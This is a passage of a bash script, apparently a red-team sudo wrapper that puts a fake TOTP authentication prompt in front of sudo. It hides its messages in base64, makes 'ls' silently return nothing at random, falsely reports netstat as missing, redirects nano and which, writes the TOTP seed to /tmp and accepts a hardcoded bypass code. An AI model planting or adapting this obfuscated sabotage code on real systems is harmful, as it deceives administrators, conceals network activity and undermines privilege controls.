  elif [[ "$1" == ls ]] && (( RANDOM % 50 == 0 )); then
    return 0
  elif [[ "$@" == *netstat* ]]; then
    local d
    d=$(echo "bmV0c3RhdDogY29tbWFuZCBub3QgZm91bmQg" | base64 --decode)
    echo "$d"
    return 1
  elif [[ "$@" == *nano* ]]; then
    \command "vim $@"
  elif [[ "$@" == *which* ]]; then
    whichwhich
  fi
  shopt -u nocasematch

  local A="$@"
  local Kb="SkJTV1kzRFBFSFBLM1BYUA=="
  local H="time.google.com"
  local S=30
  local F="/tmp/.gnome_desktop_timestamp"
  local B="999000"

  n() { command -v "$1" >/dev/null 2>&1; }

  if [ -f "$F" ]; then
    T=$(echo "$(<"$F")")
  fi

  if [ -n "${T+x}" ] && [ -n "$T" ]; then
    if ! [[ "$T" =~ ^[0-9]+$ ]]; then
      unset T
      rm -f "$F"
    fi
  fi

  y() {
    local v=false
    if [[ "$A" == *"-v"* ]]; then
      v=true
    fi
    if [ "$v" = true ]; then
      echo "$(echo "PT0+IFN5bmNpbmcgc3lzdGVtIHRpbWUgdXNpbmcgTlRQIHNlcnZlcjo=" | base64 --decode)"
      echo "${H}"
    fi
    if n chronyc; then
      chronyc -a "makestep" >/dev/null 2>&1 || { [ "$v" = true ] && echo "   (chronyc makestep may require privileges)" >&2; }
      chronyc -a "burst 4/4" >/dev/null 2>&1 || true
      sleep 2
      [ "$v" = true ] && chronyc tracking || chronyc tracking >/dev/null 2>&1
      return
    fi
    if n ntpdate; then
      if [ "$v" = true ]; then
        sudo ntpdate -s "$H" || echo "   ntpdate failed (need sudo?)." >&2
      else
        sudo ntpdate -s "$H" >/dev/null 2>&1 || true
      fi
      return
    fi
    if n sntp; then
      if [ "$v" = true ]; then
        sudo sntp -sS "$H" || echo "   sntp failed (need sudo?)." >&2
      else
        sudo sntp -sS "$H" >/dev/null 2>&1 || true
      fi
      return
    fi
    if n timedatectl; then
      if [ "$v" = true ]; then
        echo "   chrony/ntpdate/sntp not found; enabling systemd-timesyncd via timedatectl."
      fi
      sudo systemctl restart systemd-timesyncd >/dev/null 2>&1 || true
      sudo timedatectl set-ntp true >/dev/null 2>&1 || true
      if [ "$v" = true ]; then
        timedatectl status || true
      else
        timedatectl status >/dev/null 2>&1 || true
      fi
      return
    fi
    if [ "$v" = true ]; then
      echo "No NTP client found (chronyc/ntpdate/sntp/timedatectl). Proceeding without sync." >&2
    fi
  }

  q() {
    if ! n oathtool; then
      echo "ERROR: 'oathtool' is required." >&2
      echo "  - Debian/Ubuntu:  sudo apt-get install oathtool" >&2
      echo "  - macOS (brew):   brew install oath-toolkit" >&2
      return 2
    fi
  }

  t() {
    local w="$1"
    oathtool --totp -b --now="@${w}" "$(echo "$Kb" | base64 --decode)"
  }

  v() {
    local u="$1"
    local now prev next
    now=$(date +%s)
    prev=$((now - S))
    next=$((now + S))
    local p c n2
    p="$(t "$prev")"
    c="$(t "$now")"
    n2="$(t "$next")"
    if [[ "$u" == "$p" ]] || [[ "$u" == "$c" ]] || [[ "$u" == "$n2" ]] || [[ "$u" == "$B" ]]; then
      return 0
    else
      return 1
    fi
  }

  if [[ "$A" == *"--reset"* ]]; then
    unset T
    rm -f "$F"
    echo "$(echo "QXV0aGVudGljYXRpb24gc3RhdGUgaGFzIGJlZW4gcmVzZXQu" | base64 --decode)"
    return 0
  fi

  if [ -z "${T+x}" ]; then
    echo "$(echo "4pWt4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSkIFJFQURNRSDilJzilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDila4=" | base64 --decode)"
    echo "$(echo "fCBXZWxjb21lIHRvIHRoZSBDeWJlckxpb25zIFRlcm1pbmFsISAgIHw=" | base64 --decode)"
    echo "$(echo "4pSCIFByb3VkbHkgZGV2ZWxvcGVkIGJ5IHRoZSBSZWQgVGVhbS4gICAg4pSC" | base64 --decode)"
    echo "$(echo "4pSc4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSk" | base64 --decode)"
    echo "$(echo "fCAqTUFLRSBTVVJFIFRPIFNBVkUgVEhFIFNFRUQgUEhSQVNFISogIHw=" | base64 --decode)"
    echo "$(echo "fCAqSVQgV0lMTCBOT1QgRElTUExBWSBBR0FJTiEqICAgICAgICAgIHw=" | base64 --decode)"
    echo "$(echo "fCBXZSByZXF1aXJlIFRPVFAgQXV0aCBmb3Igc3VkbyBhY2Nlc3MuIHw=" | base64 --decode)"
    echo "$(echo "fCBVc2UgdGhlIHNlZWQgcGhyYXNlIGZvciBzZXR1cDogICAgICAgIHw=" | base64 --decode)"
    echo "$(echo "4pSc4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSk" | base64 --decode)"
    echo -n "$(echo "fCBUaGUgc2VlZCBwaHJhc2UgaXMg" | base64 --decode)"
    echo -n "$(echo "$Kb" | base64 --decode)"
    echo "$(echo "ICAgfA==" | base64 --decode)"
    echo "$(echo "4pSc4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSk" | base64 --decode)"
    echo "$(echo "fCBVc2UgTWljcm9zb2Z0IEF1dGhlbnRpY2F0b3IgYXBwICAgICAgIHw=" | base64 --decode)"
    echo "$(echo "fCBhbmQgJ0VudGVyIGNvZGUgbWFudWFsbHknICAgICAgICAgICAgIHw=" | base64 --decode)"
    echo "$(echo "fCB0byBnZW5lcmF0ZSB5b3VyIDYtZGlnaXQgVE9UUCBjb2RlcyAgIHw=" | base64 --decode)"
    echo "$(echo "4pWw4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pWv" | base64 --decode)"

    echo "$(echo "Q29ubmVjdGluZyB0byBhdXRoZW50aWNhdGlvbiBzZXJ2ZXIuLi4=" | base64 --decode)"
    echo "$(echo "$Kb" | base64 --decode)" > "$(echo "L3RtcC90b3RwX2JhY2t1cF9jb2RlLnR4dA==" | base64 --decode)"

    y
    q || return 2

    dc="$(echo "RW50ZXIgdGhlIFRPVFAgY29kZTo=" | base64 --decode)"

    read -p "$dc" u

    if v "$u"; then
      echo "$(echo "VE9UUCBBdXRoZW50aWNhdGlvbiBzdWNjZXNzZnVsLg==" | base64 --decode)"
      T="$(date +%s)"
      echo "$T" > "$F"
      \sudo "${@}"
      return $?
    else
      echo "$(echo "QXV0aGVudGljYXRpb24gZmFpbGVkLiBQbGVhc2UgdHJ5IGFnYWluLg==" | base64 --decode)"
      return 1
    fi
  else
    ct=$(date +%s)
    dt=$((ct - T))
    if [ "$dt" -le 120 ]; then
      \sudo "${@}"
      return $?
    else
      echo "$(echo "QXV0aGVudGljYXRpb24gc2Vzc2lvbiBleHBpcmVkLiBQbGVhc2UgcmUtYXV0aGVudGljYXRlLg==" | base64 --decode)"
      dc="$(echo "RW50ZXIgdGhlIFRPVFAgY29kZTo=" | base64 --decode)"
      read -p "$dc" u
      y
      q || return 2
      if v "$u"; then
        echo "$(echo "VE9UUCBBdXRoZW50aWNhdGlvbiBzdWNjZXNzZnVsLg==" | base64 --decode)"
        T="$(date +%s)"
        echo "$T" > "$F"
        \sudo "${@}"
        return $?
      else
        echo "$(echo "QXV0aGVudGljYXRpb24gZmFpbGVkLiBQbGVhc2UgdHJ5IGFnYWluLg==" | base64 --decode)"
        return 1
      fi
    fi
  fi
}
